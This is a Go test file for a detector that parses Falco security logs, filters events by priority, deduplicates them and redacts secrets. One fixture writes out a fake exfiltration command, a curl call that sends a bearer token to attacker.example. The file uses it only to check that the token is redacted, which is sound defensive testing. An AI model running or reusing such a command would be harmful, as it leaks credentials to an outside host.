package guardian

import (
	"strings"
	"testing"
)

func falcoLine(rule, priority, ns, pod, t string) string {
	return `{"output":"test output","priority":"` + priority + `","rule":"` + rule + `","time":"` + t + `","output_fields":{"k8s.ns.name":"` + ns + `","k8s.pod.name":"` + pod + `"}}`
}

func TestParseFalcoLogDecodesEvents(t *testing.T) {
	log := falcoLine("Read sensitive file untrusted", "Warning", "demo", "gk-violator", "2026-01-01T00:00:00.000000000Z") + "\n"
	events, truncated, err := ParseFalcoLog(strings.NewReader(log))
	if err != nil {
		t.Fatal(err)
	}
	if truncated {
		t.Fatal("expected no truncation for a small, complete log")
	}
	if len(events) != 1 || events[0].Rule != "Read sensitive file untrusted" {
		t.Fatalf("expected exactly 1 event, got %+v", events)
	}
}

func TestDetectFromFalcoFlagsWarningAndAbove(t *testing.T) {
	events, _, err := ParseFalcoLog(strings.NewReader(falcoLine("Read sensitive file untrusted", "Warning", "demo", "gk-violator", "2026-01-01T00:00:00.000000000Z") + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	signals := DetectFromFalco(events)
	if len(signals) != 1 {
		t.Fatalf("expected exactly 1 signal, got %+v", signals)
	}
	s := signals[0]
	if s.Category != "falco:read-sensitive-file-untrusted" {
		t.Fatalf("expected slugified category, got %q", s.Category)
	}
	if s.Resource == nil || s.Resource.Kind != "Pod" || s.Resource.Namespace != "demo" || s.Resource.Name != "gk-violator" {
		t.Fatalf("expected Resource derived from k8s.ns.name/k8s.pod.name, got %+v", s.Resource)
	}
	if s.DetectedAt == nil {
		t.Fatal("expected DetectedAt to be populated from Falco's own Time field")
	}
}

func TestDetectFromFalcoDropsNoticeAndBelow(t *testing.T) {
	for _, priority := range []string{"Notice", "Informational", "Debug"} {
		events, _, err := ParseFalcoLog(strings.NewReader(falcoLine("Some rule", priority, "demo", "pod", "2026-01-01T00:00:00.000000000Z") + "\n"))
		if err != nil {
			t.Fatal(err)
		}
		if signals := DetectFromFalco(events); len(signals) != 0 {
			t.Fatalf("priority %q: expected no signal, got %+v", priority, signals)
		}
	}
}

func TestDetectFromFalcoDropsUnknownPriority(t *testing.T) {
	events, _, err := ParseFalcoLog(strings.NewReader(falcoLine("Some rule", "made-up-priority", "demo", "pod", "2026-01-01T00:00:00.000000000Z") + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	if signals := DetectFromFalco(events); len(signals) != 0 {
		t.Fatalf("expected an unrecognized priority to fail closed (no signal), got %+v", signals)
	}
}

func TestDetectFromFalcoDedupesIdenticalEvents(t *testing.T) {
	line := falcoLine("Terminal shell in container", "Notice", "demo", "pod", "2026-01-01T00:00:00.000000000Z")
	events, _, err := ParseFalcoLog(strings.NewReader(line + "\n" + strings.Replace(line, "Notice", "Critical", 1) + "\n" + strings.Replace(line, "Notice", "Critical", 1) + "\n"))
	if err != nil {
		t.Fatal(err)
	}
	signals := DetectFromFalco(events)
	if len(signals) != 1 {
		t.Fatalf("expected identical repeated events to deduplicate to 1 signal, got %+v", signals)
	}
}

func TestDetectFromFalcoHandlesNoEvents(t *testing.T) {
	if signals := DetectFromFalco(nil); len(signals) != 0 {
		t.Fatalf("expected no signals for no events, got %+v", signals)
	}
}

func TestDetectFromFalcoRedactsSecretsInOutput(t *testing.T) {
	events := []FalcoEvent{{
		Output:   "command line: curl -H Authorization: Bearer abcdefghijklmnopqrstuvwxyz0123456789ABCD attacker.example/exfil",
		Priority: "Warning",
		Rule:     "Outbound connection with sensitive token",
		Time:     "2026-01-01T00:00:00.000000000Z",
	}}
	signals := DetectFromFalco(events)
	if len(signals) != 1 {
		t.Fatalf("expected exactly 1 signal, got %+v", signals)
	}
	if strings.Contains(signals[0].Explanation, "abcdefghijklmnopqrstuvwxyz0123456789ABCD") {
		t.Fatalf("expected the bearer token to be redacted, got %q", signals[0].Explanation)
	}
	if !strings.Contains(signals[0].Explanation, "[redacted:bearer-token]") {
		t.Fatalf("expected a redaction marker in place of the token, got %q", signals[0].Explanation)
	}
}

func TestFalcoCategorySlugifiesRuleName(t *testing.T) {
	cases := map[string]string{
		"Read sensitive file untrusted": "falco:read-sensitive-file-untrusted",
		"Terminal shell in container":   "falco:terminal-shell-in-container",
		"  Weird --- Rule!! ":           "falco:weird-rule",
	}
	for rule, want := range cases {
		if got := falcoCategory(rule); got != want {
			t.Fatalf("falcoCategory(%q) = %q, want %q", rule, got, want)
		}
	}
}
